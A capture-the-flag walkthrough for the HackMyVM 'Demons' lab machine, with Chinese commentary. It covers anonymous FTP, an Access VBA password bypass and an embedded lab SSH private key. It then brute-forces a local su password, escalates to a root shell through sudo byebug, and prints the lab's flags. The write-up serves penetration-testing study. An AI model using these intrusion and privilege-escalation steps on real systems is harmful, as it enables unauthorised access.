---
date: 2025-02-17T13:41:12+08:00
title : 'HackMyVM-demons'
categories:
  - Target Machine
tags:
  - hackmyvm
---

```text
$ nmap -sVC -O 192.168.1.89 -p 21,22,80 -o nmapscan/nmap_tcp

PORT   STATE SERVICE VERSION
21/tcp open  ftp     vsftpd 3.0.3
| ftp-syst:
|   STAT:
| FTP server status:
|      Connected to 192.168.1.32
|      Logged in as ftp
|      TYPE: ASCII
|      No session bandwidth limit
|      Session timeout in seconds is 300
|      Control connection is plain text
|      Data connections will be plain text
|      At session startup, client count was 3
|      vsFTPd 3.0.3 - secure, fast, stable
|_End of status
|_ftp-anon: Anonymous FTP login allowed (FTP code 230)
22/tcp open  ssh     OpenSSH 8.4p1 Debian 5 (protocol 2.0)
| ssh-hostkey:
|   3072 5e:44:8a:b1:77:0c:42:79:16:64:8d:af:b4:78:bb:b4 (RSA)
|   256 cb:0f:a7:df:7f:23:78:5a:08:e3:4f:b6:43:7c:11:84 (ECDSA)
|_  256 a0:4a:26:bf:40:08:68:c2:b1:04:88:b4:8b:a2:45:2f (ED25519)
80/tcp open  http    Apache httpd 2.4.48 ((Debian))
|_http-title:  DemonsCloseCall
|_http-server-header: Apache/2.4.48 (Debian)
MAC Address: 08:00:27:9C:E7:FA (PCS Systemtechnik/Oracle VirtualBox virtual NIC)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose
Running: Linux 4.X|5.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5
OS details: Linux 4.15 - 5.19
Network Distance: 1 hop
Service Info: OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel

$ ftp 192.168.1.89
Connected to 192.168.1.89.
220 (vsFTPd 3.0.3)
Name (192.168.1.89:dingtom): anonymous
331 Please specify the password.
Password:
230 Login successful.
Remote system type is UNIX.
Using binary mode to transfer files.
ftp> dir
229 Entering Extended Passive Mode (|||31611|)
150 Here comes the directory listing.
226 Directory send OK.
ftp> ls -la
229 Entering Extended Passive Mode (|||49467|)
150 Here comes the directory listing.
drwxr-xr-x    3 0        115          4096 Sep 16  2021 .
drwxr-xr-x    3 0        115          4096 Sep 16  2021 ..
drwxrwxrwx    2 0        0            4096 Sep 16  2021 .toolsHidden
226 Directory send OK.
ftp> cd .toolsHidden
250 Directory successfully changed.
ftp> ls -la
229 Entering Extended Passive Mode (|||12766|)
150 Here comes the directory listing.
drwxrwxrwx    2 0        0            4096 Sep 16  2021 .
drwxr-xr-x    3 0        115          4096 Sep 16  2021 ..
-rw-r--r--    1 0        0              55 Sep 10  2021 .what
-rw-------    1 1000     1000        12018 Sep 10  2021 DemonsCellsDogma.xlsx
-rwxrwxrwx    1 1000     1000       339968 Sep 16  2021 DemonsVBAMacroTools.mdb
226 Directory send OK.
ftp> get *
mget DemonsCellsDogma.xlsx [anpqy?]?
229 Entering Extended Passive Mode (|||8240|)
550 Failed to open file.
mget DemonsVBAMacroTools.mdb [anpqy?]?
229 Entering Extended Passive Mode (|||54755|)
150 Opening BINARY mode data connection for DemonsVBAMacroTools.mdb (339968 bytes).
100% |***************************************************************************|   332 KiB   12.06 MiB/s    00:00 ETA
226 Transfer complete.
339968 bytes received in 00:00 (10.99 MiB/s)
ftp> get .what
local: .what remote: .what
229 Entering Extended Passive Mode (|||47056|)
150 Opening BINARY mode data connection for .what (55 bytes).
100% |***************************************************************************|    55        5.71 KiB/s    00:00 ETA
226 Transfer complete.
55 bytes received in 00:00 (4.61 KiB/s)
ftp> bye
221 Goodbye.

$ cat .what
It is not about used tools...
But about the knowledge.
```

接下来，我在互联网上搜索了绕过文件密码的方法。在 StackOverflow 中，有人说我们可以将键 “DPB” 更改为任何无效的键，比如 “DPX”。然后，MS Access 认为此密钥无效但打开它，我们可以为文件设置自己的密码。

010 编辑器 源文件形式改一下

使用 Access 打开这个文件，会提示有错误的键，我们不要管，继续

改一下密码: 12345

这里你可能没有 Access，我给予这个私钥

```text
-----BEGIN OPENSSH PRIVATE KEY-----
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
v1x+/KC7YS6dfNAAAACmFpbUBEZW1vbnM=
-----END OPENSSH PRIVATE KEY-----

$ ssh-keygen -y -f id_rsa
ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABgQDetOAp68aW6MAOrZPdP1IQR6HlMRnXQWL64c0JMmSy7CDqMwqC64u+rw5kCFFXRFrObMkBKprICU8RSHZ0pBy0I6toGbOENfS6GYbm3BCy5LIRGksSLGXDnhGtMn5IZw5AUk4LJ2eGccqJCo148RSg52s7eEF6aW7hZJPPFolltqjGcLVdLNny6VixNTgpxkvoShMBHFVbu/6Q/eUWvrOxyGpF/CsZPCHvF4SPs9xkVUq6/VfMdawB+Ib9/FelpVIzg8KorC9+x2PBnr+5y4A7BI8Wal7pFFXZ0MsXqrB+86ygxHo223OdffV1lYhdmCsAh0JIPdG1KThz5UOPnC7miRPGnpNWun3kMiOr1x1B/OMwmH1Qvxt0S/5wGcR3RYmrht+KhCPX1wMR3IO/XprqXlew+PBhS/6XDoGaP5rX2PH8cLXU7tVcUaFdIW5suFxY9PHVFohEuZDCDoHZ270Ktw/VJy1ppq3e9IQqn5BtiT0hiaV3fKsJM28yEtUg0eE= aim@Demons

[6:50:18] dingtom@192.168.1.32:~ $ ssh -i id_rsa aim@192.168.1.89
aim@Demons:~$ id
uid=1001(aim) gid=1001(aim) groups=1001(aim)

aim@Demons:~$ cat user.txt
DemonsDontCry

aim@Demons:~$ scp key8_8.jpg dingtom@192.168.1.32:/home/dingtom


$ crunch 8 8 d3monf4 -o wordlist.txt
$ grep d3mon wordlist.txt > wordlist2.txt

aim@Demons:/home$ ls -la
total 16
drwxr-xr-x  4 root   root   4096 Sep 10  2021 .
drwxr-xr-x 18 root   root   4096 Sep 10  2021 ..
drwxr-xr-x  3 agares agares 4096 Sep 11  2021 agares
drwxr-xr-x  4 aim    aim    4096 Sep 14  2021 aim

$ scp -i id_rsa wordlist2.txt aim@192.168.1.89:/tmp
$ ./suForce -u agares -w wordlist2.txt
            _____
 ___ _   _ |  ___|__  _ __ ___ ___
/ __| | | || |_ / _ \| '__/ __/ _ \
\__ \ |_| ||  _| (_) | | | (_|  __/
|___/\__,_||_|  \___/|_|  \___\___|
-=================================-
[*] Username: agares
[*] Wordlist: wordlist2.txt
[i] Status:
    225/1372/16%/d3monf4m
[+] Password: d3monf4m Line: 225
-=================================-

aim@Demons:/tmp$ su agares
Password: d3monf4m
agares@Demons:/tmp$ cd
agares@Demons:~$ sudo -l
[sudo] password di agares:
Corrispondenza voci Defaults per agares su Demons:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

L'utente agares può eseguire i seguenti comandi su Demons:
    (ALL : ALL) /bin/byebug
agares@Demons:~$ TF=$(mktemp)
agares@Demons:~$ echo 'system("/bin/sh")' > $TF
agares@Demons:~$ sudo byebug $TF

[1, 1] in /tmp/tmp.lAOsxSNqBG
=> 1: system("/bin/sh")
(byebug) continue
# bash
root@Demons:/home/agares# cd
root@Demons:~# ls
root.txt
root@Demons:~# cat root.txt
inTheDark_BeAlone_OrLAst!
```
